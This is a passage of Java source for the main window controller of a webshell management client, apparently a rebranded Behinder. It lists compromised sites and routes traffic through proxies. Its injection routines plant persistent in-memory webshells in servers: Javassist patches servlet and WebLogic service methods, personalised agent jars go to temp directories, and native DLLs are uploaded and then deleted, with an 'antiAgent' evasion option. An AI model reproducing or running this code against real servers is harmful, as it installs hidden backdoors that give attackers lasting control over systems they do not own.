package com.feishu.client.ui.controller;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.net.Authenticator;
import java.net.InetSocketAddress;
import java.net.PasswordAuthentication;
import java.net.Proxy;
import java.net.URL;
import java.security.SecureRandom;
import java.sql.Timestamp;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Date;
import java.util.HashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Random;
import java.util.jar.JarEntry;
import java.util.concurrent.ExecutorCompletionService;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;
import java.util.regex.Pattern;
import java.util.stream.Collectors;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import javafx.application.Platform;
import javafx.beans.property.SimpleStringProperty;
import javafx.beans.property.StringProperty;
import javafx.beans.value.ObservableValue;
import javafx.collections.FXCollections;
import javafx.collections.ObservableList;
import javafx.fxml.FXML;
import javafx.fxml.FXMLLoader;
import javafx.geometry.Insets;
import javafx.geometry.Orientation;
import javafx.geometry.Pos;
import javafx.scene.Node;
import javafx.scene.Parent;
import javafx.scene.Scene;
import javafx.scene.control.Alert;
import javafx.scene.control.Button;
import javafx.scene.control.ButtonType;
import javafx.scene.control.CheckBox;
import javafx.scene.control.ComboBox;
import javafx.scene.control.ContextMenu;
import javafx.scene.control.Label;
import javafx.scene.control.MenuItem;
import javafx.scene.control.RadioButton;
import javafx.scene.control.ScrollBar;
import javafx.scene.control.SelectionMode;
import javafx.scene.control.SeparatorMenuItem;
import javafx.scene.control.TableCell;
import javafx.scene.control.TableColumn;
import javafx.scene.control.TableRow;
import javafx.scene.control.TableView;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import javafx.scene.control.TitledPane;
import javafx.scene.control.ToggleGroup;
import javafx.scene.control.Tooltip;
import javafx.scene.control.TreeItem;
import javafx.scene.control.TreeView;
import javafx.scene.image.Image;
import javafx.scene.image.ImageView;
import javafx.scene.input.Clipboard;
import javafx.scene.input.ClipboardContent;
import javafx.scene.layout.ColumnConstraints;
import javafx.scene.layout.GridPane;
import javafx.scene.layout.HBox;
import javafx.scene.paint.Color;
import javafx.stage.FileChooser;
import javafx.stage.Stage;
import javafx.stage.Window;
import javassist.ByteArrayClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;
import javassist.NotFoundException;
import com.feishu.client.core.AppConstants;
import com.feishu.client.core.Constants;
import com.feishu.client.core.ICrypt;
import com.feishu.client.core.Params;
import com.feishu.client.core.ShellService;
import com.feishu.client.dao.ShellManager;
import com.feishu.client.dao.TransProtocolDao;
import com.feishu.client.entity.TransProtocol;
import com.feishu.client.utils.OKHttpClientUtil;
import com.feishu.client.utils.Utils;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * 处理主界面的交互逻辑。
 */
public class MainController {
    private static final double CATAGORY_COLUMN_VISIBLE_PERCENT = 12.0d;
    private static final double CATAGORY_COLUMN_HIDDEN_PERCENT = 0.0d;
    private static final double SHELL_LIST_COLUMN_VISIBLE_PERCENT = 88.0d;
    private static final double SHELL_LIST_COLUMN_HIDDEN_PERCENT = 100.0d;
    private static final long SHELL_ALIVE_SCAN_TIMEOUT_MILLIS = TimeUnit.SECONDS.toMillis(75L);
    private static final int SHELL_ALIVE_SCAN_CONCURRENCY = 10;
    private volatile boolean aliveCheckRunning;

    @FXML
    private TreeView treeview;

    @FXML
    private TableView shellListTable;

    @FXML
    private TableColumn idCol;

    @FXML
    private TableColumn urlCol;

    @FXML
    private TableColumn ipCol;

    @FXML
    private TableColumn typeCol;

    @FXML
    private TableColumn osCol;

    @FXML
    private TableColumn commentCol;

    @FXML
    private TableColumn addTimeCol;

    @FXML
    private TableColumn statusCol;

    @FXML
    private ColumnConstraints catagoryColumn;

    @FXML
    private ColumnConstraints shellListColumn;

    @FXML
    private MenuItem proxySetupBtn;

    @FXML
    private Label checkAliveBtn;

    @FXML
    private Label importBtn;

    @FXML
    private Label transProtocolBtn;

    @FXML
    private TextField searchShellTxt;

    @FXML
    private Label statusLabel;

    @FXML
    private Label searchShellLabel;

    @FXML
    private Label proxyStatusLabel;

    @FXML
    private Button toggleCatagoryPaneBtn;

    @FXML
    private TitledPane catagoryPane;

    @FXML
    private TitledPane shellListPane;

    @FXML
    private TreeView catagoryTreeView;
    private ShellManager shellManager;
    private TransProtocolDao transProtocolDao;
    public static Map<String, Object> currentProxy = new HashMap();
    private ComboBox transProtocolCombo = new ComboBox();
    private Map<String, Map<String, Object>> targetClasses = new HashMap();
    private int COL_INDEX_URL = 0;
    private int COL_INDEX_IP = 1;
    private int COL_INDEX_TYPE = 2;
    private int COL_INDEX_OS = 3;
    private int COL_INDEX_ADDTIME = 4;
    private int COL_INDEX_STATUS = 5;
    private int COL_INDEX_COMMENT = 6;
    private int COL_INDEX_ID = 7;
    private int COL_INDEX_MEMTYPE = 8;
    public MainController() {
        try {
            this.shellManager = new ShellManager();
            this.transProtocolDao = new TransProtocolDao();
        } catch (Exception e) {
            showErrorMessage("错误", "数据库文件丢失");
            System.exit(0);
        }
    }

    /**
     * 初始化 initialize 相关数据或状态。
     *
     */
    public void initialize() {
        try {
            initCatagoryList();
            initShellList();
            initToolbar();
            initBottomBar();
            initMemshellTargetClassMap();
            loadProxy();
        } catch (Exception e) {
        }
    }

    /**
     * 初始化 initBottomBar 相关数据或状态。
     *
     */
    private void initBottomBar() {
    }

    /**
     * 加载 loadProxy 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void loadProxy() throws Exception {
        JSONObject proxyObj = this.shellManager.findProxy("default");
        int status = proxyObj.getInt("status");
        String type = proxyObj.getString("type");
        String ip = proxyObj.getString("ip");
        String port = proxyObj.get(AppConstants.FIELD_PORT).toString();
        String username = proxyObj.getString(AppConstants.PROXY_USERNAME_KEY);
        String password = proxyObj.getString("password");
        if (status == Constants.PROXY_ENABLE) {
            currentProxy.put(AppConstants.PROXY_USERNAME_KEY, username);
            currentProxy.put("password", password);
            InetSocketAddress proxyAddr = new InetSocketAddress(ip, Integer.parseInt(port));
            Proxy proxy = null;
            if (type.equals("HTTP")) {
                proxy = new Proxy(Proxy.Type.HTTP, proxyAddr);
                currentProxy.put("proxy", proxy);
            } else if (type.equals("SOCKS")) {
                proxy = new Proxy(Proxy.Type.SOCKS, proxyAddr);
                currentProxy.put("proxy", proxy);
            }
            OKHttpClientUtil.setProxy(proxy);
            this.proxyStatusLabel.getGraphic().setVisible(true);
            this.proxyStatusLabel.setText("代理生效中");
        }
    }

    /**
     * 初始化 initIcons 相关数据或状态。
     *
     */
    private void initIcons() {
        try {
            this.searchShellLabel.setGraphic(new ImageView(new Image((InputStream) new ByteArrayInputStream(Utils.getResourceData("com/feishu/client/resource/search.png")))));
        } catch (Exception e) {
        }
    }

    /**
     * 初始化 initToolbar 相关数据或状态。
     *
     */
    private void initToolbar() {
        initIcons();
        this.proxySetupBtn.setOnAction(event -> {
            Alert inputDialog = new Alert(Alert.AlertType.NONE);
            inputDialog.setResizable(true);
            Window window = inputDialog.getDialogPane().getScene().getWindow();
            window.setOnCloseRequest(e -> {
                window.hide();
            });
            ToggleGroup statusGroup = new ToggleGroup();
            RadioButton enableRadio = new RadioButton("启用");
            RadioButton disableRadio = new RadioButton("禁用");
            enableRadio.setToggleGroup(statusGroup);
            disableRadio.setToggleGroup(statusGroup);
            HBox statusHbox = new HBox();
            statusHbox.setSpacing(10.0d);
            statusHbox.getChildren().add(enableRadio);
            statusHbox.getChildren().add(disableRadio);
            GridPane proxyGridPane = new GridPane();
            proxyGridPane.setVgap(15.0d);
            proxyGridPane.setPadding(new Insets(20.0d, 20.0d, 0.0d, 10.0d));
            Label typeLabel = new Label("类型：");
            ComboBox typeCombo = new ComboBox();
            typeCombo.setItems(FXCollections.observableArrayList("HTTP", "SOCKS"));
            typeCombo.getSelectionModel().select(0);
            Label IPLabel = new Label("IP地址：");
            TextField IPText = new TextField();
            Label PortLabel = new Label("端口：");
            TextField PortText = new TextField();
            Label userNameLabel = new Label("用户名：");
            TextField userNameText = new TextField();
            Label passwordLabel = new Label("密码：");
            TextField passwordText = new TextField();
            Button cancelBtn = new Button("取消");
            Button saveBtn = new Button("保存");
            saveBtn.setDefaultButton(true);
            try {
                JSONObject proxyObj = this.shellManager.findProxy("default");
                if (proxyObj != null) {
                    int status = proxyObj.getInt("status");
                    if (status == Constants.PROXY_ENABLE) {
                        enableRadio.setSelected(true);
                    } else if (status == Constants.PROXY_DISABLE) {
                        disableRadio.setSelected(true);
                    }
                    String type = proxyObj.getString("type");
                    if (type.equals("HTTP")) {
                        typeCombo.getSelectionModel().select(0);
                    } else if (type.equals("SOCKS")) {
                        typeCombo.getSelectionModel().select(1);
                    }
                    String ip = proxyObj.getString("ip");
                    String port = proxyObj.get(AppConstants.FIELD_PORT).toString();
                    IPText.setText(ip);
                    PortText.setText(port);
                    String username = proxyObj.getString(AppConstants.PROXY_USERNAME_KEY);
                    String password = proxyObj.getString("password");
                    userNameText.setText(username);
                    passwordText.setText(password);
                }
            } catch (Exception stopException) {
                this.statusLabel.setText("代理服务器配置加载失败。");
            }
            saveBtn.setOnAction(saveEvent -> {
                if (disableRadio.isSelected()) {
                    currentProxy.put("proxy", null);
                    OKHttpClientUtil.setProxy(null);
                    this.proxyStatusLabel.getGraphic().setVisible(false);
                    this.proxyStatusLabel.setText("");
                    try {
                        this.shellManager.updateProxy("default", typeCombo.getSelectionModel().getSelectedItem().toString(), IPText.getText(), PortText.getText(), userNameText.getText(), passwordText.getText(), Constants.PROXY_DISABLE);
                    } catch (Exception ignoredException) {
                    }
                    inputDialog.getDialogPane().getScene().getWindow().hide();
                    return;
                }
                try {
                    this.shellManager.updateProxy("default", typeCombo.getSelectionModel().getSelectedItem().toString(), IPText.getText(), PortText.getText(), userNameText.getText(), passwordText.getText(), Constants.PROXY_ENABLE);
                } catch (Exception e4) {
                }
                if (!userNameText.getText().trim().equals("")) {
                    final String proxyUser = userNameText.getText().trim();
                    final String proxyPassword = passwordText.getText();
                    Authenticator.setDefault(new Authenticator() {
                        /**
                         * 获取 getPasswordAuthentication 相关数据或状态。
                         *
                         * @return 处理后的结果数据
                         */
                        @Override // java.net.Authenticator
                        public PasswordAuthentication getPasswordAuthentication() {
                            return new PasswordAuthentication(proxyUser, proxyPassword.toCharArray());
                        }
                    });
                } else {
                    Authenticator.setDefault(null);
                }
                currentProxy.put(AppConstants.PROXY_USERNAME_KEY, userNameText.getText());
                currentProxy.put("password", passwordText.getText());
                InetSocketAddress proxyAddr = new InetSocketAddress(IPText.getText(), Integer.parseInt(PortText.getText()));
                String type2 = typeCombo.getValue().toString();
                Proxy proxy = null;
                if (type2.equals("HTTP")) {
                    proxy = new Proxy(Proxy.Type.HTTP, proxyAddr);
                    currentProxy.put("proxy", proxy);
                } else if (type2.equals("SOCKS")) {
                    proxy = new Proxy(Proxy.Type.SOCKS, proxyAddr);
                    currentProxy.put("proxy", proxy);
                }
                OKHttpClientUtil.setProxy(proxy);
                this.proxyStatusLabel.getGraphic().setVisible(true);
                this.proxyStatusLabel.setText("代理生效中");
                inputDialog.getDialogPane().getScene().getWindow().hide();
            });
            cancelBtn.setOnAction(e4 -> {
                inputDialog.getDialogPane().getScene().getWindow().hide();
            });
            proxyGridPane.add(statusHbox, 1, 0);
            proxyGridPane.add(typeLabel, 0, 1);
            proxyGridPane.add(typeCombo, 1, 1);
            proxyGridPane.add(IPLabel, 0, 2);
            proxyGridPane.add(IPText, 1, 2);
            proxyGridPane.add(PortLabel, 0, 3);
            proxyGridPane.add(PortText, 1, 3);
            proxyGridPane.add(userNameLabel, 0, 4);
            proxyGridPane.add(userNameText, 1, 4);
            proxyGridPane.add(passwordLabel, 0, 5);
            proxyGridPane.add(passwordText, 1, 5);
            HBox buttonBox = new HBox();
            buttonBox.setSpacing(20.0d);
            buttonBox.setAlignment(Pos.CENTER);
            buttonBox.getChildren().add(cancelBtn);
            buttonBox.getChildren().add(saveBtn);
            GridPane.setColumnSpan(buttonBox, 2);
            proxyGridPane.add(buttonBox, 0, 6);
            inputDialog.getDialogPane().setContent(proxyGridPane);
            inputDialog.showAndWait();
        });
        this.checkAliveBtn.setOnMouseClicked(event2 -> {
            if (this.aliveCheckRunning) {
                Utils.showInfoMessage("提示", "批量检测正在进行中，请等待当前任务完成。");
                return;
            }
            Alert alert = new Alert(Alert.AlertType.CONFIRMATION);
            alert.setResizable(true);
            alert.setHeaderText("");
            alert.setContentText("请确认是否批量检测网站列表中所有站点的存活状态？");
            Optional<ButtonType> result = alert.showAndWait();
            if (!result.isPresent() || result.get() != ButtonType.OK) {
                return;
            }
            startAliveCheck();
        });
        this.searchShellTxt.textProperty().addListener((observable, oldValue, newValue) -> {
            try {
                this.shellListTable.getItems().clear();
                JSONArray shellList = this.shellManager.findShellByUrl(newValue);
                fillShellRows(shellList);
            } catch (Exception e) {
            }
        });
        this.importBtn.setOnMouseClicked(event3 -> {
            try {
                importData();
            } catch (Exception e) {
                this.statusLabel.setText("导入失败：" + e.getMessage());
            }
        });
        this.transProtocolBtn.setOnMouseClicked(event4 -> {
            FXMLLoader loader = new FXMLLoader(getClass().getResource("/com/feishu/client/ui/TransProtocolPane.fxml"));
            try {
                Parent transProtocolPane = (Parent) loader.load();
                TransProtocolPaneController transProtocolPaneController = (TransProtocolPaneController) loader.getController();
                transProtocolPaneController.init();
                Stage stage = new Stage();
                stage.setTitle("传输协议配置");
                stage.getIcons().add(new Image((InputStream) new ByteArrayInputStream(Utils.getResourceData("com/feishu/client/resource/logo.jpg"))));
                Scene scene = new Scene(transProtocolPane);
                scene.getRoot().setStyle("-fx-font-family: 'Arial'");
                stage.setScene(scene);
                stage.show();
            } catch (Exception e) {
                e.printStackTrace();
            }
        });
    }

    /**
     * 检查 checkSingleAlive 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private boolean checkSingleAlive() {
        return true;
    }

    /**
     * 处理 injectMemShell 业务逻辑。
     *
     * @param shellID shellID 参数
     * @param type type 参数
     * @param path path 参数
     * @param isAntiAgent isAntiAgent 参数
     */
    private void injectMemShell(int shellID, String type, String path, boolean isAntiAgent) {
        this.statusLabel.setText("正在植入内存马……");
        Runnable runner = () -> {
            try {
                if (!path.startsWith("/")) {
                    Platform.runLater(() -> {
                        Utils.showErrorMessage("错误", "路径必须以\"/\"开头");
                        this.statusLabel.setText("内存马植入错误，路径必须以\"/\"开头");
                    });
                    return;
                }
                Pattern.compile(path);
                JSONObject shellEntity = this.shellManager.findShell(shellID);
                ShellService shellService = new ShellService(shellEntity);
                shellService.doConnect();
                String osInfo = shellEntity.getString("os");
                if (osInfo == null || osInfo.equals("")) {
                    int randStringLength = new SecureRandom().nextInt(3000);
                    String randString = Utils.getRandomString(randStringLength);
                    JSONObject basicInfoObj = new JSONObject(shellService.getBasicInfo(randString));
                    osInfo = new String(Base64.getDecoder().decode(basicInfoObj.getString("osInfo")), "UTF-8").toLowerCase();
                }
                int osType = Utils.getOSType(osInfo);
                if (type.equals("AgentNoFile")) {
                    injectAgentNoFile(shellService, path, isAntiAgent);
                } else if (type.equals("Agent")) {
                    injectAgent(shellService, osType, path, isAntiAgent);
                }
                addMemShellRow(shellEntity, type, path);
            } catch (Exception e) {
                e.printStackTrace();
                Platform.runLater(() -> {
                    this.statusLabel.setText("注入失败：" + e.getMessage());
                });
            }
        };
        Thread worker = new Thread(runner);
        worker.start();
    }

    /**
     * 初始化 initMemshellTargetClassMap 相关数据或状态。
     *
     */
    private void initMemshellTargetClassMap() {
        Map<String, Object> targetClassJavaxMap = new HashMap<>();
        targetClassJavaxMap.put("methodName", AppConstants.FIELD_SERVICE);
        List<String> paramJavaxClsStrList = new ArrayList<>();
        paramJavaxClsStrList.add("javax.servlet.ServletRequest");
        paramJavaxClsStrList.add("javax.servlet.ServletResponse");
        targetClassJavaxMap.put("paramList", paramJavaxClsStrList);
        this.targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        Map<String, Object> targetClassJakartaMap = new HashMap<>();
        targetClassJakartaMap.put("methodName", AppConstants.FIELD_SERVICE);
        List<String> paramJakartaClsStrList = new ArrayList<>();
        paramJakartaClsStrList.add("jakarta.servlet.ServletRequest");
        paramJakartaClsStrList.add("jakarta.servlet.ServletResponse");
        targetClassJakartaMap.put("paramList", paramJakartaClsStrList);
        this.targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        this.targetClasses.put("jakarta.servlet.http.HttpServlet", targetClassJakartaMap);
        Map<String, Object> targetClassWeblogicMap = new HashMap<>();
        targetClassWeblogicMap.put("methodName", "execute");
        List<String> paramWeblogicClsStrList = new ArrayList<>();
        paramWeblogicClsStrList.add("javax.servlet.ServletRequest");
        paramWeblogicClsStrList.add("javax.servlet.ServletResponse");
        targetClassWeblogicMap.put("paramList", paramWeblogicClsStrList);
        this.targetClasses.put("weblogic.servlet.internal.ServletStubImpl", targetClassWeblogicMap);
    }

    /**
     * 处理 injectAgentNoFile 业务逻辑。
     *
     * @param shellService shellService 参数
     * @param path path 参数
     * @param isAntiAgent isAntiAgent 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void injectAgentNoFile(ShellService shellService, String path, boolean isAntiAgent) throws Exception {
        JSONObject responseObj = shellService.getMemShellTargetClass();
        if (responseObj.getString("status").equals("success")) {
            JSONObject msgObj = new JSONObject(responseObj.getString("msg"));
            String className = msgObj.getString("className").replaceFirst("/", "").replace("/", AppConstants.PACKAGE_SEPARATOR).replace(".class", "");
            String classBody = msgObj.getString("classBody");
            byte[] targetClassByte = Base64.getDecoder().decode(classBody);
            ClassPool cp = ClassPool.getDefault();
            cp.insertClassPath(new ByteArrayClassPath(className, targetClassByte));
            CtClass targetClass = cp.get(className);
            Map<String, Object> map = this.targetClasses.get(className);
            String methodName = map.get("methodName").toString();
            List<String> paramList = (List) map.get("paramList");
            List<CtClass> paramClasses = (List) paramList.stream().map(c -> {
                CtClass ctClass = null;
                try {
                    ctClass = cp.get(c);
                } catch (NotFoundException e) {
                    e.printStackTrace();
                }
                return ctClass;
            }).collect(Collectors.toList());
            CtMethod ctMethod = targetClass.getDeclaredMethod(methodName, (CtClass[]) paramClasses.toArray(new CtClass[paramClasses.size()]));
            ICrypt cryptor = shellService.getCryptor();
            ctMethod.insertBefore(String.format(className.startsWith("jakarta.") ? Constants.shellCodeWithDecrypt.replace("javax.servlet.", "jakarta.servlet.") : Constants.shellCodeWithDecrypt, path, Base64.getEncoder().encodeToString(cryptor.getDecodeClsBytes()), "Decrypt"));
            targetClass.detach();
            byte[] hackedClass = targetClass.toBytecode();
            shellService.injectAgentNoFileMemShell(className, Base64.getEncoder().encodeToString(hackedClass), isAntiAgent);
        }
    }

    /**
     * 处理 personalizedAgentJar 业务逻辑。
     *
     * @param jarPath jarPath 参数
     * @param path path 参数
     * @param decryptClassStr decryptClassStr 参数
     * @param decryptName decryptName 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] personalizedAgentJar(String jarPath, String path, String decryptClassStr, String decryptName) throws Exception {
        Map<String, String> params = new HashMap<>();
        params.put("path", path);
        params.put("decryptClassStr", decryptClassStr);
        params.put("decryptName", decryptName);
        params.put("shellCode", Constants.shellCodeWithDecrypt);
        String newMemShellClsName = Utils.getRandomClassName("com/feishu/client/payload/java/MemShell");
        byte[] entryBytes = Params.getParamedClass(Utils.getResourceData("com/feishu/client/resource/tools/MemShell.class"), params, newMemShellClsName);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ZipOutputStream zipOutputStream = new ZipOutputStream(bos);
        ZipInputStream zipInputStream = new ZipInputStream(new ByteArrayInputStream(Utils.getResourceData(jarPath)));
        ZipEntry nextEntry = zipInputStream.getNextEntry();
        while (true) {
            ZipEntry entry = nextEntry;
            if (entry != null) {
                if (entry.getName().equals("com/feishu/client/payload/java/MemShell.class")) {
                    zipOutputStream.putNextEntry(new ZipEntry(newMemShellClsName + ".class"));
                    zipOutputStream.write(entryBytes);
                    zipOutputStream.closeEntry();
                } else if (entry.getName().equals("META-INF/MANIFEST.MF")) {
                    zipOutputStream.putNextEntry(new JarEntry(entry.getName()));
                    ByteArrayOutputStream contentBos = new ByteArrayOutputStream();
                    byte[] content = new byte[(int) entry.getSize()];
                    int i = zipInputStream.read(content);
                    while (true) {
                        int length = i;
                        if (length <= 0) {
                            break;
                        }
                        contentBos.write(content, 0, length);
                        i = zipInputStream.read(content);
                    }
                    byte[] contentBytes = contentBos.toByteArray();
                    zipOutputStream.write(Utils.replaceBytes(contentBytes, "com/feishu/client/payload/java/MemShell".replace("/", AppConstants.PACKAGE_SEPARATOR).getBytes(), newMemShellClsName.replace("/", AppConstants.PACKAGE_SEPARATOR).getBytes()));
                    zipOutputStream.closeEntry();
                } else {
                    zipOutputStream.putNextEntry(new JarEntry(entry.getName()));
                    byte[] content2 = new byte[(int) entry.getSize()];
                    int i2 = zipInputStream.read(content2);
                    while (true) {
                        int length2 = i2;
                        if (length2 <= 0) {
                            break;
                        }
                        zipOutputStream.write(content2, 0, length2);
                        i2 = zipInputStream.read(content2);
                    }
                    zipOutputStream.closeEntry();
                }
                nextEntry = zipInputStream.getNextEntry();
            } else {
                zipOutputStream.close();
                return bos.toByteArray();
            }
        }
    }

    /**
     * 处理 injectAgent 业务逻辑。
     *
     * @param shellService shellService 参数
     * @param osType osType 参数
     * @param path path 参数
     * @param isAntiAgent isAntiAgent 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void injectAgent(ShellService shellService, int osType, String path, boolean isAntiAgent) throws Exception {
        String libPath;
        String libPath2 = Utils.getRandomString(6);
        if (osType == Constants.OS_TYPE_WINDOWS) {
            libPath = "c:/windows/temp/" + libPath2;
        } else {
            libPath = "/tmp/" + libPath2;
        }
        String jarPath = "com/feishu/client/resource/tools/tools_" + osType + ".jar";
        ICrypt cryptor = shellService.getCryptor();
        byte[] personalizedJarBytes = personalizedAgentJar(jarPath, path, Base64.getEncoder().encodeToString(cryptor.getDecodeClsBytes()), "Decrypt");
        shellService.uploadFile(libPath, personalizedJarBytes, true);
        shellService.loadJar(libPath);
        shellService.injectAgentMemShell(libPath, path, Utils.getKey("rebeyond"), isAntiAgent);
        if (osType == Constants.OS_TYPE_WINDOWS) {
            try {
                JSONObject basicInfoMap = new JSONObject(shellService.getBasicInfo(Utils.getWhatever()).getString("msg"));
                String arch = new String(Base64.getDecoder().decode(basicInfoMap.getString("arch")), "UTF-8").toLowerCase();
                String remoteUploadPath = "c:/windows/temp/" + Utils.getRandomString(new Random().nextInt(10)) + ".log";
                if (arch.indexOf("64") >= 0) {
                    byte[] nativeLibraryFileContent = Utils.getResourceData("com/feishu/client/resource/native/JavaNative_x64.dll");
                    shellService.uploadFile(remoteUploadPath, nativeLibraryFileContent, true);
                    shellService.freeFile(remoteUploadPath, libPath);
                    if (isAntiAgent) {
                        shellService.antiAgent(remoteUploadPath);
                    }
                    shellService.deleteFile(remoteUploadPath);
                } else {
                    byte[] nativeLibraryFileContent2 = Utils.getResourceData("com/feishu/client/resource/native/JavaNative_x32.dll");
                    shellService.uploadFile(remoteUploadPath, nativeLibraryFileContent2, true);
                    shellService.freeFile(remoteUploadPath, libPath);
                    if (isAntiAgent) {
                        shellService.antiAgent(remoteUploadPath);
                    }
                    shellService.deleteFile(remoteUploadPath);
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }

    /**
     * 新增 addMemShellRow 相关数据或状态。
     *
     * @param shellEntity shellEntity 参数
     * @param type type 参数
     * @param path path 参数
     */
    private void addMemShellRow(JSONObject shellEntity, String type, String path) {
        try {
            String memUrl = Utils.getBaseUrl(shellEntity.getString("url")) + path;
            shellEntity.put("url", memUrl);
            int memType = getMemTypeFromType(type);
            shellEntity.put("memType", memType);
            addShell(shellEntity);
            loadShellList();
            this.shellListTable.getSelectionModel().select(this.shellListTable.getItems().size() - 1);
            Platform.runLater(() -> {
                this.statusLabel.setText("注入完成。");
            });
        } catch (Exception e) {
            Platform.runLater(() -> {
                this.statusLabel.setText("注入完成，但是shell入库失败：" + e.getMessage());
            });
        }
    }

    /**
     * 处理 clearRemoteDll 业务逻辑。
     *
     */
    private void clearRemoteDll() {
    }

    /**
     * 初始化 initCatagoryList 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void initCatagoryList() throws Exception {
        initCatagoryTree();
        initCatagoryMenu();
        initCatagoryToggleButton();
        setCatagoryPaneVisible(false);
    }

    /**
     * 初始化 initShellList 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void initShellList() throws Exception {
        initShellTable();
        loadShellList();
        loadContextMenu();
    }

    /**
     * 初始化 initShellTable 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void initShellTable() throws Exception {
        this.shellListTable.getSelectionModel().setSelectionMode(SelectionMode.MULTIPLE);
        this.shellListTable.setColumnResizePolicy(TableView.CONSTRAINED_RESIZE_POLICY);
        this.shellListTable.skinProperty().addListener((observable, oldValue, newValue) -> {
            Platform.runLater(() -> {
                hideShellListHorizontalScrollBar();
            });
        });
        this.shellListTable.widthProperty().addListener((observable, oldValue, newValue) -> {
            Platform.runLater(() -> {
                hideShellListHorizontalScrollBar();
            });
        });
        Platform.runLater(() -> {
            hideShellListHorizontalScrollBar();
        });
        ObservableList<TableColumn<List<StringProperty>, ?>> tcs = this.shellListTable.getColumns();
        for (int i = 1; i < tcs.size(); i++) {
            int j = i - 1;
            tcs.get(i).setCellValueFactory(data -> {
                return (ObservableValue) ((List) data.getValue()).get(j);
            });
        }
        this.idCol.setCellFactory(col -> {
            TableCell<Alert, String> cell = new TableCell<Alert, String>() {
                /**
                 * 更新 updateItem 相关数据或状态。
                 *
                 * @param item item 参数
                 * @param empty empty 参数
                 */
                @Override // javafx.scene.control.Cell
                public void updateItem(String item, boolean empty) {
                    super.updateItem(item, empty);
                    setText(null);
                    setGraphic(null);
                    if (!empty) {
                        int rowIndex = getIndex() + 1;
                        setText(String.valueOf(rowIndex));
                        setAlignment(Pos.CENTER);
                    }
                }
            };
            return cell;
        });
        this.statusCol.setCellFactory(col2 -> {
            TableCell<Alert, String> cell = new TableCell<Alert, String>() {
                /**
                 * 更新 updateItem 相关数据或状态。
                 *
                 * @param item item 参数
                 * @param empty empty 参数
                 */
                @Override // javafx.scene.control.Cell
                public void updateItem(String item, boolean empty) {
                    super.updateItem(item, empty);
                    if (empty) {
                        setGraphic(null);
                        return;
                    }
                    Object rowItem = getTableRow().getItem();
                    if (rowItem != null) {
                        try {
                            String memType = ((StringProperty) ((List) getTableRow().getItem()).get(MainController.this.COL_INDEX_MEMTYPE)).getValue();
                            String iconPath = null;
                            if (item.equals("0")) {
                                if (memType.equals("0")) {
                                    iconPath = "com/feishu/client/resource/alive.png";
                                } else {
                                    iconPath = "com/feishu/client/resource/memshell_alive.png";
                                }
                            } else if (item.equals("1")) {
                                if (memType.equals("0")) {
                                    iconPath = "com/feishu/client/resource/dead.png";
                                } else {
                                    iconPath = "com/feishu/client/resource/memshell_dead.png";
                                }
                            }
                            Image image = new Image((InputStream) new ByteArrayInputStream(Utils.getResourceData(iconPath)));
                            setGraphic(new ImageView(image));
                            setAlignment(Pos.CENTER);
                            return;
                        } catch (Exception e) {
                            e.printStackTrace();
                            setText(item);
                            return;
                        }
                    }
                    setGraphic(null);
                }
            };
            return cell;
        });
        this.shellListTable.setRowFactory(tv -> {
            TableRow<List<StringProperty>> row = new TableRow<>();
            row.setOnMouseClicked(event -> {
                if (event.getClickCount() == 2 && !row.isEmpty()) {
                    String url = ((StringProperty) ((List) row.getItem()).get(this.COL_INDEX_URL)).getValue();
                    String shellID = ((StringProperty) ((List) row.getItem()).get(this.COL_INDEX_ID)).getValue();
                    try {
                        openShell(url, shellID, false);
                    } catch (Exception e) {
                        e.printStackTrace();
                        this.statusLabel.setText("shell打开失败。");
                    }
                }
            });
            return row;
        });
    }

    /**
     * 处理 hideShellListHorizontalScrollBar 业务逻辑。
     *
     */
    private void hideShellListHorizontalScrollBar() {
        for (Node node : this.shellListTable.lookupAll(".scroll-bar")) {
            if (node instanceof ScrollBar) {
                ScrollBar scrollBar = (ScrollBar) node;
                if (scrollBar.getOrientation() == Orientation.HORIZONTAL) {
                    scrollBar.setManaged(false);
                    scrollBar.setVisible(false);
                    scrollBar.setPrefHeight(0.0d);
                    scrollBar.setMaxHeight(0.0d);
                }
            }
        }
    }

    /**
     * 检查 checkUrl 相关数据或状态。
     *
     * @param urlString urlString 参数
     * @return 处理后的结果数据
     */
    private boolean checkUrl(String urlString) {
        try {
            new URL(urlString.trim());
            return true;
        } catch (Exception e) {
            showErrorMessage("错误", "URL格式错误");
            return false;
        }
    }

    /**
     * 检查 checkPassword 相关数据或状态。
     *
     * @param password password 参数
     * @return 处理后的结果数据
     */
    private boolean checkPassword(String password) {
        if (password.length() > 255) {
            showErrorMessage("错误", "密码长度不应大于255个字符");
            return false;
        }
        if (password.length() < 1) {
            showErrorMessage("错误", "密码不能为空，请输入密码");
            return false;
        }
        return true;
    }

    /**
     * 检查 checkTransProtocolId 相关数据或状态。
     *
     * @param transProtocolCombo transProtocolCombo 参数
     * @return 处理后的结果数据
     */
    private boolean checkTransProtocolId(ComboBox transProtocolCombo) {
        if (transProtocolCombo.getUserData() == null || transProtocolCombo.getValue() == null) {
            showErrorMessage("错误", "传输协议不能为空");
            return false;
        }
        return true;
    }

    /**
